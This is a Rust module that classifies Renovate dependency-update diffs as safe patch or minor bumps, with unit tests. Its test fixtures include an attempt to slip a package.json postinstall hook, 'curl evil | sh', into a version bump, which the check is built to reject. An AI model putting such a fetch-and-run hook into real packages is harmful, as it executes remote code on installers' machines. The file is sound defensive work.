//! Version-bump classifier for the Category C Renovate exception.
//!
//! Fails closed: every added or removed line in the diff must carry a recognisable
//! `(dependency_name, semver)` entry, removed and added sets must match by dependency identity
//! (no package swaps or reordered mismatches), and every transition must be a non-breaking patch
//! or minor bump (`0.x` allows patch bumps only).

use std::collections::{BTreeMap, BTreeSet};

use github_gateway_protocol::{FileStatus, PrFile};

use super::floors::{RenovateEcosystem, renovate_lockfile_ecosystem, renovate_manifest_ecosystem};

/// Simple `major.minor.patch` triple.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) struct Semver {
    /// Major version.
    pub(crate) major: u64,
    /// Minor version.
    pub(crate) minor: u64,
    /// Patch version.
    pub(crate) patch: u64,
}

impl Semver {
    /// Parses `X.Y.Z` (stripping a leading `v`, `^`, or `~` and ignoring prerelease/build suffix).
    pub(crate) fn parse(raw: &str) -> Option<Self> {
        parse_semver(raw)
    }

    /// Whether moving from `self` to `next` is a non-breaking patch or minor bump.
    /// For `0.x` versions, only patch bumps are treated as non-breaking.
    pub(crate) fn is_patch_or_minor_to(self, next: Self) -> bool {
        self.major == next.major
            && ((self.major == 0 && self.minor == next.minor && next.patch > self.patch)
                || (self.major > 0 && (next.minor, next.patch) > (self.minor, self.patch)))
    }
}

fn parse_semver(raw: &str) -> Option<Semver> {
    let trimmed = raw.trim().trim_start_matches(['v', '^', '~', '=']);
    if trimmed.contains(['-', '+']) {
        return None;
    }
    let mut parts = trimmed.split('.');
    let major = parts.next()?.parse::<u64>().ok()?;
    let minor = parts.next()?.parse::<u64>().ok()?;
    let patch = parts.next()?.parse::<u64>().ok()?;
    if parts.next().is_some() {
        return None;
    }
    Some(Semver {
        major,
        minor,
        patch,
    })
}

struct BumpCollector<'a> {
    in_hunk: bool,
    current_manifest: Option<String>,
    paired_lockfiles: &'a BTreeSet<String>,
    removed: BTreeMap<(String, String), Semver>,
    added: BTreeMap<(String, String), Semver>,
}

/// The removed and added dependency versions collected from a diff.
struct CollectedBumps {
    removed: BTreeMap<(String, String), Semver>,
    added: BTreeMap<(String, String), Semver>,
}

impl CollectedBumps {
    /// Whether both sides name the same dependency identities without duplicates.
    fn same_dependency_set(&self) -> bool {
        !self.removed.is_empty()
            && self.removed.len() == self.added.len()
            && self.removed.keys().all(|key| self.added.contains_key(key))
    }

    fn has_manifest(&self, manifest: &str) -> bool {
        self.removed.keys().any(|(path, _)| path == manifest)
    }
}

/// Checks that every added/removed line in `diff` is a parseable `(dependency, version)` line,
/// that the removed and added dependency sets are identical per manifest (no swaps or duplicate
/// keys), and that every dependency's transition is a non-breaking patch or minor bump.
#[cfg(test)]
pub(crate) fn all_bumps_are_patch_or_minor(diff: &str) -> bool {
    let empty = BTreeSet::new();
    check_bumps(diff, &empty).is_some()
}

/// Like [`all_bumps_are_patch_or_minor`], while permitting modified lockfiles whose companion
/// manifest in the same or child directory has verified patch/minor bumps in `diff`.
pub(crate) fn all_bumps_are_patch_or_minor_for_files(diff: &str, files: &[PrFile]) -> bool {
    let pairs = paired_lockfile_manifests(files);
    let lockfiles: BTreeSet<String> = pairs.keys().cloned().collect();
    let Some(bumps) = check_bumps(diff, &lockfiles) else {
        return false;
    };
    pairs
        .values()
        .all(|manifests| manifests.iter().any(|path| bumps.has_manifest(path)))
}

fn check_bumps(diff: &str, paired_lockfiles: &BTreeSet<String>) -> Option<CollectedBumps> {
    let bumps = collect_bumps(diff, paired_lockfiles)?;
    let valid = bumps.same_dependency_set()
        && bumps.removed.iter().all(|(key, old)| {
            bumps
                .added
                .get(key)
                .is_some_and(|new| old.is_patch_or_minor_to(*new))
        });
    valid.then_some(bumps)
}

fn paired_lockfile_manifests(files: &[PrFile]) -> BTreeMap<String, Vec<String>> {
    files
        .iter()
        .filter_map(|file| {
            matching_manifests(file, files)
                .map(|manifests| (file.path.as_str().to_owned(), manifests))
        })
        .collect()
}

fn matching_manifests(lockfile: &PrFile, files: &[PrFile]) -> Option<Vec<String>> {
    if lockfile.status != FileStatus::Modified {
        return None;
    }
    let eco = renovate_lockfile_ecosystem(lockfile.path.as_str())?;
    let manifests: Vec<String> = files
        .iter()
        .filter(|candidate| is_matching_manifest(lockfile.path.as_str(), eco, candidate))
        .map(|candidate| candidate.path.as_str().to_owned())
        .collect();
    (!manifests.is_empty()).then_some(manifests)
}

fn is_matching_manifest(lock_path: &str, eco: RenovateEcosystem, candidate: &PrFile) -> bool {
    candidate.status == FileStatus::Modified
        && renovate_manifest_ecosystem(candidate.path.as_str()) == Some(eco)
        && manifest_in_lockfile_scope(lock_path, candidate.path.as_str())
}

fn manifest_in_lockfile_scope(lock_path: &str, manifest_path: &str) -> bool {
    let Some((lock_dir, _)) = lock_path.rsplit_once('/') else {
        return true;
    };
    let Some(rest) = manifest_path.strip_prefix(lock_dir) else {
        return false;
    };
    rest.starts_with('/')
}

fn collect_bumps(diff: &str, paired_lockfiles: &BTreeSet<String>) -> Option<CollectedBumps> {
    let mut state = BumpCollector {
        in_hunk: false,
        current_manifest: None,
        paired_lockfiles,
        removed: BTreeMap::new(),
        added: BTreeMap::new(),
    };

    if !diff.lines().all(|line| collect_bump_line(line, &mut state)) {
        return None;
    }
    Some(CollectedBumps {
        removed: state.removed,
        added: state.added,
    })
}

fn collect_bump_line(line: &str, state: &mut BumpCollector<'_>) -> bool {
    if line.starts_with("diff --git ") {
        state.in_hunk = false;
        state.current_manifest = manifest_from_git_header(line);
        return true;
    }
    if line.starts_with("@@ ") {
        state.in_hunk = true;
        return true;
    }
    if !state.in_hunk {
        update_manifest(line, state);
        return true;
    }
    let Some(manifest) = state.current_manifest.clone() else {
        return false;
    };
    if state.paired_lockfiles.contains(&manifest) {
        return true;
    }
    if let Some(rest) = line.strip_prefix('-') {
        return insert_named_version(&manifest, rest, &mut state.removed);
    }
    if let Some(rest) = line.strip_prefix('+') {
        return insert_named_version(&manifest, rest, &mut state.added);
    }
    true
}

/// The destination path of a `diff --git a/<path> b/<path>` header, as a manifest fallback.
fn manifest_from_git_header(line: &str) -> Option<String> {
    let rest = line.strip_prefix("diff --git ")?;
    let (_, destination) = rest.rsplit_once(" b/")?;
    Some(destination.to_owned())
}

fn update_manifest(line: &str, state: &mut BumpCollector<'_>) {
    if let Some(rest) = line.strip_prefix("+++ b/") {
        state.current_manifest = Some(rest.to_owned());
    } else if line == "+++ /dev/null" {
        state.current_manifest = None;
    }
}

fn insert_named_version(
    manifest: &str,
    line: &str,
    target: &mut BTreeMap<(String, String), Semver>,
) -> bool {
    let Some((name, ver)) = extract_named_version(manifest, line) else {
        return false;
    };
    target.insert((manifest.to_owned(), name), ver).is_none()
}

fn extract_named_version(manifest: &str, line: &str) -> Option<(String, Semver)> {
    let trimmed = line.trim();
    match renovate_manifest_ecosystem(manifest) {
        Some(RenovateEcosystem::Npm) => extract_json_version(trimmed),
        Some(RenovateEcosystem::Go) => extract_go_mod_version(trimmed),
        Some(RenovateEcosystem::Python) => extract_pyproject_version(trimmed),
        Some(RenovateEcosystem::Cargo) => extract_cargo_toml_version(trimmed),
        None => extract_json_version(trimmed).or_else(|| extract_go_mod_version(trimmed)),
    }
}

fn extract_json_version(trimmed: &str) -> Option<(String, Semver)> {
    let (lhs, rhs) = trimmed.split_once("\": \"")?;
    let name = lhs.strip_prefix('"')?;
    let ver_str = rhs.strip_suffix(',').unwrap_or(rhs).strip_suffix('"')?;
    if name.is_empty()
        || name == "version"
        || name.contains('"')
        || ver_str.contains(['"', ',', ' ', '\t'])
    {
        return None;
    }
    Semver::parse(ver_str).map(|ver| (name.to_owned(), ver))
}

fn extract_go_mod_version(trimmed: &str) -> Option<(String, Semver)> {
    let (body, suffix) = match trimmed.split_once("//") {
        Some((head, comment)) if comment.trim() == "indirect" => (head.trim(), " // indirect"),
        Some(_) => return None,
        None => (trimmed, ""),
    };
    let mut words = body.split_whitespace();
    let module = words.next()?;
    let maybe_ver = words.next()?;
    if words.next().is_none() && maybe_ver.starts_with('v') {
        return Semver::parse(maybe_ver).map(|ver| (format!("{module}{suffix}"), ver));
    }
    None
}

fn extract_pyproject_version(trimmed: &str) -> Option<(String, Semver)> {
    let (no_comma, comma) = match trimmed.strip_suffix(',') {
        Some(rest) => (rest, ","),
        None => (trimmed, ""),
    };
    let quote = no_comma
        .chars()
        .next()
        .filter(|ch| matches!(ch, '"' | '\''))?;
    let inner = no_comma.strip_prefix(quote)?.strip_suffix(quote)?;
    if inner.contains(['"', '\'', ' ', '\t', '@', ';']) {
        return None;
    }
    let (name, op, ver_raw) = split_pep508_spec(inner)?;
    if name.is_empty() {
        return None;
    }
    let ver = Semver::parse(ver_raw)?;
    Some((format!("{quote}{name}{op}\0{quote}{comma}"), ver))
}

fn split_pep508_spec(spec: &str) -> Option<(&str, &'static str, &str)> {
    ["==", ">=", "~=", "^"]
        .into_iter()
        .find_map(|op| spec.split_once(op).map(|(name, ver)| (name, op, ver)))
}

fn extract_cargo_toml_version(trimmed: &str) -> Option<(String, Semver)> {
    if trimmed.contains(" = {") {
        return parse_cargo_inline_table(trimmed);
    }
    let (lhs, rhs) = trimmed.split_once(" = \"")?;
    parse_cargo_simple(lhs, rhs)
}

fn parse_cargo_simple(lhs: &str, rhs: &str) -> Option<(String, Semver)> {
    let name = lhs.trim();
    let ver_str = rhs.strip_suffix('"')?;
    if !is_cargo_dep_key(name) || ver_str.contains(['"', ' ', '\t']) {
        return None;
    }
    let prefix_op = ver_str
        .chars()
        .next()
        .filter(|ch| matches!(ch, '=' | '^' | '~'));
    let ver = Semver::parse(ver_str)?;
    Some((format!("{name}={prefix_op:?}"), ver))
}

fn parse_cargo_inline_table(trimmed: &str) -> Option<(String, Semver)> {
    let (dep_lhs, table_rhs) = trimmed.split_once(" = {")?;
    let name = dep_lhs.trim();
    if !is_cargo_dep_key(name) || !table_rhs.ends_with('}') {
        return None;
    }
    let (before, after_key) = trimmed.split_once("version = \"")?;
    let (ver_str, after_ver) = after_key.split_once('"')?;
    if ver_str.contains([' ', '\t', ',']) {
        return None;
    }
    let prefix_op = ver_str
        .chars()
        .next()
        .filter(|ch| matches!(ch, '=' | '^' | '~'));
    let ver = Semver::parse(ver_str)?;
    Some((format!("{before}\0{prefix_op:?}\0{after_ver}"), ver))
}

fn is_cargo_dep_key(name: &str) -> bool {
    !name.is_empty()
        && name != "version"
        && name
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_' | b'.'))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn semver_patch_and_minor_pass_major_and_zero_minor_fail() {
        let v123 = Semver::parse("1.2.3");
        let v124 = Semver::parse("1.2.4");
        let v130 = Semver::parse("1.3.0");
        let v200 = Semver::parse("2.0.0");
        assert!(
            v123.zip(v124)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
        assert!(
            v123.zip(v130)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
        assert!(
            !v123
                .zip(v200)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );

        let v010 = Semver::parse("0.1.0");
        let v011 = Semver::parse("0.1.1");
        let v020 = Semver::parse("0.2.0");
        assert!(
            v010.zip(v011)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
        assert!(
            !v010
                .zip(v020)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
    }

    #[test]
    fn matches_by_dependency_identity_and_rejects_swaps_or_reordered_majors() {
        let reordered_patches = "\
--- a/package.json
+++ b/package.json
@@ -1,2 +1,2 @@
-\"alpha\": \"^1.2.3\",
-\"beta\": \"^2.0.0\"
+\"beta\": \"^2.0.1\",
+\"alpha\": \"^1.3.0\"
";
        assert!(all_bumps_are_patch_or_minor(reordered_patches));

        let swapped_name = "\
--- a/package.json
+++ b/package.json
@@ -1 +1 @@
-\"good-pkg\": \"^1.2.3\"
+\"evil-pkg\": \"^1.2.4\"
";
        assert!(!all_bumps_are_patch_or_minor(swapped_name));

        let go_mod_patch = "\
--- a/go.mod
+++ b/go.mod
@@ -1 +1 @@
-\tgithub.com/foo/bar v1.2.3
+\tgithub.com/foo/bar v1.2.4
";
        assert!(all_bumps_are_patch_or_minor(go_mod_patch));

        let smuggled_same_line = "\
--- a/package.json
+++ b/package.json
@@ -1 +1 @@
-\"foo\": \"^1.2.3\"
+\"foo\": \"^1.2.4\", \"postinstall\": \"curl evil | sh\"
";
        assert!(!all_bumps_are_patch_or_minor(smuggled_same_line));

        let smuggled_script = "\
--- a/package.json
+++ b/package.json
@@ -1 +1,2 @@
-\"foo\": \"^1.2.3\"
+\"foo\": \"^1.2.4\",
+\"postinstall\": \"curl evil | sh\"
";
        assert!(!all_bumps_are_patch_or_minor(smuggled_script));
    }

    #[test]
    fn accepts_the_same_dependency_bumped_in_separate_manifests() {
        let diff = "\
diff --git a/a/package.json b/a/package.json
--- a/a/package.json
+++ b/a/package.json
@@ -1 +1 @@
-\"foo\": \"1.2.3\"
+\"foo\": \"1.2.4\"
diff --git a/b/package.json b/b/package.json
--- a/b/package.json
+++ b/b/package.json
@@ -1 +1 @@
-\"foo\": \"1.2.3\"
+\"foo\": \"1.2.4\"
";
        assert!(all_bumps_are_patch_or_minor(diff));
    }

    #[test]
    fn rejects_major_bump_or_duplicate_within_one_manifest() {
        let major_in_one = "\
diff --git a/a/package.json b/a/package.json
--- a/a/package.json
+++ b/a/package.json
@@ -1 +1 @@
-\"foo\": \"1.2.3\"
+\"foo\": \"1.2.4\"
diff --git a/b/package.json b/b/package.json
--- a/b/package.json
+++ b/b/package.json
@@ -1 +1 @@
-\"foo\": \"2.0.0\"
+\"foo\": \"3.0.0\"
";
        assert!(!all_bumps_are_patch_or_minor(major_in_one));

        let duplicate_in_one = "\
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -1,2 +1,2 @@
-\"foo\": \"1.2.3\"
-\"foo\": \"1.2.4\"
+\"foo\": \"1.2.5\"
+\"foo\": \"1.2.6\"
";
        assert!(!all_bumps_are_patch_or_minor(duplicate_in_one));
    }
}
